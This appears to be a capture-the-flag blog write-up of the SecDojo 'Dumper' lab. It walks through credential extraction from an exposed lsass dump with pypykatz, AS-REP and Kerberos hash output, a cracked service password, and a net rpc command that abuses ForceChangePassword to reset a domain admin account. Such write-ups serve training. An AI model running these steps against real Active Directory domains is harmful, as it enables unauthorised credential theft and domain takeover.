---
layout: post
title: "nighthawk - SecDojo - Dumper"
date: 2026-11-29
---

## Description

A web directory full of process dumps. One lsass minidump is enough to start, and BloodHound finishes the job with ForceChangePassword.

## 10.8.0.100 — the dump host

![](/assets/img/secdojo/dumper/01.webp)

**Enumerating port 80**

![](/assets/img/secdojo/dumper/02.webp)
The port 80 listing shows a handful of files and one directory.

![](/assets/img/secdojo/dumper/03.webp)
`/dumps/process/` is a directory of process dumps, `.DMP` files served straight off the web root.

![](/assets/img/secdojo/dumper/04.webp)
One of them is an lsass dump. `pypykatz` reads it offline:

```text
pypykatz lsa minidump lsass.DMP > output.txt
```

![](/assets/img/secdojo/dumper/05.webp)
The dump carries a credential that is local admin here — first host down.

![](/assets/img/secdojo/dumper/06.webp)

## 10.8.0.101 — the DC

![](/assets/img/secdojo/dumper/07.webp)
Reused against `.101` it gives low-privileged access as `kat`.

![](/assets/img/secdojo/dumper/08.webp)

**Login winrm**

![](/assets/img/secdojo/dumper/09.webp)

**AS-REP roasting and kerberoasting**

![](/assets/img/secdojo/dumper/10.webp)

![](/assets/img/secdojo/dumper/11.webp)

```text
$krb5asrep$23$louis.dojo@DUMP.LOCAL:ebcfb83c95c5bc2ca6afe10d66eeb689$7d2e41eed96ca0b3314fcdf90bd3581d8bb0ea99f7de86a8c115be2ba1e7a2643640a94639e2c15759f11fc86892aa4f7b47a4a0486660c4008c820366cb7d4c020db223a4f3fd9a7eca132549a382e0945cb4aac312a7253b838d904cf708e7edbfe9970b3cf9bef60256758fa047fffeda1c9a7c14f488f3aba18eb1234713fa04c057e1e6ad9a274b180f4a98ef74c50198fa476f47b0e315073573509571814e3d12f21cfefc
ebbec3c07dbe8bbd00635a1b42c7bc5507169749fe48e13dcac37130450f27b6b541b67205ec6b5aa77986d5efa89a99ee30fe84761fd2f16e9065aed3e12833

$krb5tgs$23$*cleaning.svc$DUMP.LOCAL$dump.local/cleaning.svc*$02aac57315d1762d0768f4ea50c2ac74$cc260176929c17cf784c76bc596b84d5cca77f2fb6cf709c8801696ea0d8fc8086da1a303d12d2e1c59d25c0f209323199386313b417c2b427bf0e0afb63bd4e168525a08205956b608894ddc94bd3fe43e56487f53afa50d6e57b6cefdb53722914f4d431c8083ec6559833d764
6b5fa63a25dfcdafb428ce0390bbbd37a64eacf4500c830c587e1b39b33866d1575e8309be0f282a18cc7c6dcb0d90ee4c8246f9589ff4314333db8cc65f3340677444991bdfe1969f7b593befff706aa99dfb7dc87e169c8462d761b9d3060510a103b64e1108176e90d3a4d7b21ea40890e8289d428ac08a65319bdd8a716e98657efc884925ce7db5b8c79ed9713a9282298fb0c209b794773da483b
c1b98d0ae46de26088a985cb8ab7e43d1ba3fcd715446c9e2dd4a38732b0768ffb2c1216821b56ff1ba1fdfa23e13d79df7478b5bd8defb768174632c7192774186e640a7d54f5a1ebefc0542669a91433a72839f0286f87f85620f08c4f6b2da2ff157f7b9c5f1785c8e80a7dcfbcec5ee1d046f2ae4b9033f9fdfdecdd177937ca22462998ae58963e778a91a644fb9ce2b31d8b6e53e62ce2006844a
d4a6b22249767f0690731acce8031084aa60b8bff412bd3935789c6c37eb460478ed7aedbfeb9a33bb7f51494d4b2b2b3e0a199dc14a3abdc079d5277966d28a3502a17a53891c86329fe454ddb83dda3f4ab3b35d64781fc3660d1241bac5ac4f5b23022c26b3981e1d6f61dc611f1b4e973d0bd4250154ab6d4954ad62fac872ff34c564b1c9fa13be259ead5bb320461dda995f906859534a9784cfd
c52c1e6b36c801f91d2f46e820eb1651b49ebe8640434a66ddc80c9c4cb5adc329d3939b7f59419013aa129fe52894e5b91032adb7ad190b2110e0c0dc109c8a2bd7ef87c192008eeae7309697a2e615944d904ea8e2baf8e6f24258ef2e4a6f44cb2c521e97d75ff0304451c75ebc9b405ad48fb679c9c0d4394b2c847991689b5d85a52b920f84378244b7179b96046c497f9f689c7c338d598eac29a
443b66970140858db70d450c55974cce96dfef0fcc5b5b0252317ae4d00b4d474efe28207d86b918cc6369dce4c154e0a0d31632327e51189635edc3103b8aa25cc06e1b101483c253bdfe5f36d64897179f731e8e047700081424048b250bfad7cd973b585f7c508f91a301ec9452207573b2f5f73058a3d3895432c844de7426f4add9be4f250f958d5aa3437a3a32771cca42b75a15660198a2d427c
996fefc28a46d19a7d23612727701f1510696b26a5382868fa9da3c04b43081f19b5317fc17fbbcb0e7eb2c66a14185208db47759fd0a76ab318fdfd1c0327bc8ddbcd32355ec47e68722d535cd6993245febf040a60bdd992cd2a61050f44640bfcd2134d6a82b43a1c6ddc23c7894d41d493109f669387a7b10abaa0aebb9409e7380f73714bb3f26
```

![](/assets/img/secdojo/dumper/12.webp)
`cleaning.svc` cracks to something memorable:

```text
cleaning.svc:qwerty123
```

**Collecting with bloodhound.py**

![](/assets/img/secdojo/dumper/13.webp)

**Analysing in BloodHound**

![](/assets/img/secdojo/dumper/14.webp)
`cleaning.svc` has ForceChangePassword over `BACKUP.ADM` — one RPC call from here.

**Abuse**

```bash
net rpc password "BACKUP.ADM" "newP@ssword2026" -U "dump.local"/"cleaning.svc"%"qwerty123" -S "10.8.0.101"
```

![](/assets/img/secdojo/dumper/15.webp)
Password reset, `BACKUP.ADM` is a domain admin: the DC is owned.

![](/assets/img/secdojo/dumper/16.webp)
A whole domain out of one exposed dump directory.

## Takeaways

- Exposed crash dumps are credential material; `pypykatz` needs nothing but the file.
- A reused local admin password collapses the second host for free.
- ForceChangePassword from BloodHound is quieter than cracking anything.
